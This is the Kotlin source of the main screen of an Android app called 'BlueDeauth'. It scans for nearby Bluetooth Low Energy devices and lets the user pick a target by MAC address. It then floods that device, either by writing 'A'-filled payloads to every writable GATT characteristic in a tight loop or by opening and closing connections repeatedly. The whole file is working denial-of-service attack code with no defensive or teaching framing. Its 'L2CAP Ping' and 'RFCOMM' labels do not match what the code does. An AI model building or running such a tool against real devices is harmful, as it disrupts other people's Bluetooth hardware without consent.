package com.bluedeauth

import android.Manifest
import android.bluetooth.BluetoothAdapter
import android.bluetooth.BluetoothDevice
import android.bluetooth.BluetoothGatt
import android.bluetooth.BluetoothGattCallback
import android.bluetooth.BluetoothGattCharacteristic
import android.bluetooth.BluetoothGattService
import android.bluetooth.BluetoothManager
import android.bluetooth.BluetoothProfile
import android.bluetooth.le.BluetoothLeScanner
import android.bluetooth.le.ScanCallback
import android.bluetooth.le.ScanResult
import android.bluetooth.le.ScanSettings
import android.content.Context
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.util.Log
import android.view.View
import android.widget.AdapterView
import android.widget.ArrayAdapter
import android.widget.Button
import android.widget.EditText
import android.widget.ListView
import android.widget.Spinner
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import java.util.*

class MainActivity : AppCompatActivity() {

    private lateinit var bluetoothManager: BluetoothManager
    private lateinit var bluetoothAdapter: BluetoothAdapter
    private lateinit var bluetoothLeScanner: BluetoothLeScanner

    private val scanCallback = object : ScanCallback() {
        override fun onScanResult(callbackType: Int, result: ScanResult) {
            runOnUiThread {
                val device = result.device
                if (device.name != null && !foundDevices.any { it.address == device.address }) {
                    foundDevices.add(device)
                    deviceAdapter.notifyDataSetChanged()
                }
            }
        }

        override fun onScanFailed(errorCode: Int) {
            runOnUiThread {
                Toast.makeText(this@MainActivity, "Scan failed: $errorCode", Toast.LENGTH_SHORT).show()
                btnScan.isEnabled = true
                btnScan.text = "Scan Devices"
            }
        }
    }

    private val foundDevices = mutableListOf<BluetoothDevice>()
    private lateinit var deviceAdapter: DeviceAdapter
    private var selectedDevice: BluetoothDevice? = null
    private var attackRunning = false
    private var gatt: BluetoothGatt? = null
    private val handler = Handler(Looper.getMainLooper())

    private lateinit var btnScan: Button
    private lateinit var btnAttack: Button
    private lateinit var lvDevices: ListView
    private lateinit var etTarget: EditText
    private lateinit var etPacketSize: EditText
    private lateinit var etDuration: EditText
    private lateinit var spAttackType: Spinner

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        bluetoothManager = getSystemService(Context.BLUETOOTH_SERVICE) as BluetoothManager
        bluetoothAdapter = bluetoothManager.adapter
        bluetoothLeScanner = bluetoothAdapter.bluetoothLeScanner

        btnScan = findViewById(R.id.btnScan)
        btnAttack = findViewById(R.id.btnAttack)
        lvDevices = findViewById(R.id.lvDevices)
        etTarget = findViewById(R.id.etTarget)
        etPacketSize = findViewById(R.id.etPacketSize)
        etDuration = findViewById(R.id.etDuration)
        spAttackType = findViewById(R.id.spAttackType)

        deviceAdapter = DeviceAdapter(this, foundDevices)
        lvDevices.adapter = deviceAdapter

        setupPermissions()
        setupListeners()
    }

    private fun setupPermissions() {
        val permissions = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            arrayOf(
                Manifest.permission.BLUETOOTH_SCAN,
                Manifest.permission.BLUETOOTH_CONNECT,
                Manifest.permission.ACCESS_FINE_LOCATION
            )
        } else {
            arrayOf(
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION
            )
        }

        val needed = permissions.filter { ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED }
        if (needed.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, needed, 1001)
        }
    }

    private fun setupListeners() {
        btnScan.setOnClickListener {
            if (!checkPermissions()) return@setOnClickListener
            startScan()
        }

        btnAttack.setOnClickListener {
            if (!checkPermissions()) return@setOnClickListener
            if (attackRunning) {
                stopAttack()
            } else {
                startAttack()
            }
        }

        lvDevices.onItemClickListener = AdapterView.OnItemClickListener { _, _, position, _ ->
            selectedDevice = foundDevices[position]
            etTarget.setText(selectedDevice?.address)
            Toast.makeText(this, "Selected: ${selectedDevice?.name} (${selectedDevice?.address})", Toast.LENGTH_SHORT).show()
        }

        val attackTypes = arrayOf("L2CAP Ping Flood (GATT Write)", "RFCOMM Connect Flood")
        spAttackType.adapter = ArrayAdapter(this, android.R.layout.simple_spinner_item, attackTypes).also {
            it.setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item)
        }
    }

    private fun checkPermissions(): Boolean {
        val perms = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            arrayOf(Manifest.permission.BLUETOOTH_SCAN, Manifest.permission.BLUETOOTH_CONNECT)
        } else {
            arrayOf(Manifest.permission.ACCESS_FINE_LOCATION)
        }
        return perms.all { ContextCompat.checkSelfPermission(this, it) == PackageManager.PERMISSION_GRANTED }
    }

    private fun startScan() {
        if (!bluetoothAdapter.isEnabled) {
            Toast.makeText(this, "Enable Bluetooth first", Toast.LENGTH_SHORT).show()
            return
        }

        foundDevices.clear()
        deviceAdapter.notifyDataSetChanged()
        btnScan.isEnabled = false
        btnScan.text = "Scanning..."

        val settings = ScanSettings.Builder()
            .setScanMode(ScanSettings.SCAN_MODE_LOW_LATENCY)
            .setLegacy(true)
            .build()

        bluetoothLeScanner.startScan(null, settings, scanCallback)

        handler.postDelayed({
            bluetoothLeScanner.stopScan(scanCallback)
            btnScan.isEnabled = true
            btnScan.text = "Scan Devices"
            Toast.makeText(this, "Found ${foundDevices.size} devices", Toast.LENGTH_SHORT).show()
        }, 10000)
    }

    private fun startAttack() {
        val targetAddr = etTarget.text.toString().trim()
        if (targetAddr.isEmpty()) {
            Toast.makeText(this, "Enter target MAC address", Toast.LENGTH_SHORT).show()
            return
        }

        val packetSize = etPacketSize.text.toString().toIntOrNull() ?: 600
        val duration = etDuration.text.toString().toIntOrNull() ?: 30
        val attackType = spAttackType.selectedItemPosition

        attackRunning = true
        btnAttack.text = "Stop Attack"
        btnScan.isEnabled = false

        val device = bluetoothAdapter.getRemoteDevice(targetAddr)
        
        if (attackType == 0) {
            startL2PingAttack(device, packetSize, duration)
        } else {
            startRfcommAttack(device, duration)
        }
    }

    private fun startL2PingAttack(device: BluetoothDevice, packetSize: Int, duration: Int) {
        Log.d("BlueDeauth", "Starting L2PING attack on ${device.address}")
        
        gatt = device.connectGatt(this, false, object : BluetoothGattCallback() {
            override fun onConnectionStateChange(gatt: BluetoothGatt, status: Int, newState: Int) {
                if (newState == BluetoothProfile.STATE_CONNECTED) {
                    runOnUiThread {
                        Toast.makeText(this@MainActivity, "Connected, discovering services...", Toast.LENGTH_SHORT).show()
                    }
                    gatt.discoverServices()
                } else if (newState == BluetoothProfile.STATE_DISCONNECTED) {
                    runOnUiThread {
                        if (attackRunning) {
                            Toast.makeText(this@MainActivity, "Disconnected", Toast.LENGTH_SHORT).show()
                        }
                    }
                }
            }

            override fun onServicesDiscovered(gatt: BluetoothGatt, status: Int) {
                if (status == BluetoothGatt.GATT_SUCCESS) {
                    val writableChars = mutableListOf<BluetoothGattCharacteristic>()
                    gatt.services.forEach { service ->
                        service.characteristics.forEach { char ->
                            val props = char.properties
                            if (props and BluetoothGattCharacteristic.PROPERTY_WRITE != 0 ||
                                props and BluetoothGattCharacteristic.PROPERTY_WRITE_NO_RESPONSE != 0) {
                                writableChars.add(char)
                            }
                        }
                    }

                    if (writableChars.isEmpty()) {
                        runOnUiThread {
                            Toast.makeText(this@MainActivity, "No writable characteristics found", Toast.LENGTH_SHORT).show()
                            stopAttack()
                        }
                        return
                    }

                    runOnUiThread {
                        Toast.makeText(this@MainActivity, "Attack started: ${writableChars.size} writable chars", Toast.LENGTH_SHORT).show()
                    }

                    val payload = ByteArray(packetSize.coerceAtMost(512)).also { Arrays.fill(it, 0x41.toByte()) }
                    val endTime = System.currentTimeMillis() + duration * 1000L
                    var count = 0

                    Thread {
                        while (attackRunning && System.currentTimeMillis() < endTime) {
                            writableChars.forEach { char ->
                                char.writeType = if (char.properties and BluetoothGattCharacteristic.PROPERTY_WRITE != 0) {
                                    BluetoothGattCharacteristic.WRITE_TYPE_DEFAULT
                                } else {
                                    BluetoothGattCharacteristic.WRITE_TYPE_NO_RESPONSE
                                }
                                char.value = payload
                                gatt.writeCharacteristic(char)
                                count++
                            }
                            Thread.sleep(1)
                        }
                        runOnUiThread {
                            Toast.makeText(this@MainActivity, "L2PING done: $count packets sent", Toast.LENGTH_LONG).show()
                            stopAttack()
                        }
                    }.start()
                }
            }

            override fun onCharacteristicWrite(gatt: BluetoothGatt, characteristic: BluetoothGattCharacteristic, status: Int) {
                // Ignore
            }
        })
    }

    private fun startRfcommAttack(device: BluetoothDevice, duration: Int) {
        Log.d("BlueDeauth", "Starting RFCOMM attack on ${device.address}")
        var count = 0
        var success = 0
        val endTime = System.currentTimeMillis() + duration * 1000L

        Thread {
            while (attackRunning && System.currentTimeMillis() < endTime) {
                val tempGatt = device.connectGatt(this@MainActivity, false, object : BluetoothGattCallback() {
                    override fun onConnectionStateChange(gatt: BluetoothGatt, status: Int, newState: Int) {
                        if (newState == BluetoothProfile.STATE_CONNECTED) {
                            success++
                            gatt.disconnect()
                            gatt.close()
                        }
                    }
                })
                count++
                try {
                    Thread.sleep(10)
                } catch (e: InterruptedException) {
                    break
                }
                if (tempGatt != null) {
                    try { tempGatt.close() } catch (e: Exception) {}
                }
            }
            runOnUiThread {
                Toast.makeText(this@MainActivity, "RFCOMM done: $count attempts, $success connected", Toast.LENGTH_LONG).show()
                stopAttack()
            }
        }.start()
    }

    private fun stopAttack() {
        attackRunning = false
        gatt?.disconnect()
        gatt?.close()
        gatt = null
        btnAttack.text = "Start Attack"
        btnScan.isEnabled = true
    }

    override fun onDestroy() {
        super.onDestroy()
        stopAttack()
        bluetoothLeScanner.stopScan(scanCallback)
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == 1001 && grantResults.any { it != PackageManager.PERMISSION_GRANTED }) {
            Toast.makeText(this, "Permissions required for Bluetooth", Toast.LENGTH_LONG).show()
        }
    }
}